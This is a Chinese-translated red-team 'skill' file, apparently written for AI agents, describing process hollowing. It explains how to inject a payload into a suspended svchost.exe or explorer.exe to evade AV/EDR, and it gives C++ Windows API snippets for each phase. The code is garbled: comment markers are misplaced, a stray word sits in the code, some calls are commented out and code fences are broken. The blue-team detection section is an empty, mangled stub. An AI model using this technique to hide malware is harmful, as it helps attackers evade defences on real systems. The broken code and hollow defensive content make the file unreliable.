---
name: process-hollowing
title: 进程镂空（Process Hollowing）
description: 通过将恶意代码注入到合法挂起进程的内存空间（进程镂空 / Process Hollowing）来执行高级规避。本技能详细说明通过将恶意活动隐藏在 svchost.exe 或 explorer.exe 等受信任进程背后，从而绕过静态与动态分析的技术。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [process-hollowing, evasion, red-teaming, memory-injection, malware-development, defense-evasion]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/evasion/process-hollowing/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 进程镂空（Process Hollowing）

## 使用场景
- 在红队演练中开发定制恶意软件或建立隐蔽持久化时，此时标准可执行文件投放受到严密监控并被 AV/EDR 拦截。
- 在内存中隐蔽执行无文件落地的 Payload。


## 前置条件
- 正在对具备防御的目标环境开展演练（存在 EDR/AV）
- 理解目标的安全栈（Defender、CrowdStrike、Carbon Black 等）
- Payload 开发框架（msfvenom、Cobalt Strike、自定义工具）
- 与目标操作系统/EDR 匹配的测试环境，用于演练前验证

## 工作流程

### 阶段 1：创建一个挂起的合法进程

```cpp
# 概念：Windows API STARTUPINFO si;
PROCESS_INFORMATION pi;
ZeroMemory(&si, sizeof(si));
ZeroMemory(&pi, sizeof(pi));
si.cb = sizeof(si);

// CreateProcessA("C:\\Windows\\System32\\svchost.exe", NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi);
```

### 阶段 2：取消映射（镂空）原始代码

```cpp
# typedef NTSTATUS(WINAPI* _NtUnmapViewOfSection)(HANDLE ProcessHandle, PVOID BaseAddress);
_NtUnmapViewOfSection NtUnmapViewOfSection = (_NtUnmapViewOfSection)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtUnmapViewOfSection");

// NtUnmapViewOfSection(pi.hProcess, pBaseAddress);
```

### 阶段 3：分配内存并写入 Payload

```cpp
# nimbly PVOID pNewBase = VirtualAllocEx(pi.hProcess, pBaseAddress, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

// WriteProcessMemory(pi.hProcess, pNewBase, pPayload, dwSize, NULL);
```

### 阶段 4：恢复线程

```cpp
# CONTEXT ctx;
ctx.ContextFlags = CONTEXT_FULL;
GetThreadContext(pi.hThread, &ctx);

// SetThreadContext(pi.hThread, &ctx);
ResumeThread(pi.hThread); // ```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Create Suspended ] --> B{Injection Successful ]}
    B -->|Yes| C[Resume Thread ]
    B -->|No| D[Check Antivirus ]
    C --> E[Execution ]
```

## 🔵 蓝队检测与防御
- **API 监控**：**内存扫描**：**EDR 启发式检测**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
进程镂空 —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- MITRE ATT&CK：[Process Injection: Process Hollowing](https://attack.mitre.org/techniques/T1055/012/)
- Tenable：[Understanding Process Hollowing](https://www.tenable.com/blog/understanding-process-hollowing)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/evasion/process-hollowing/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
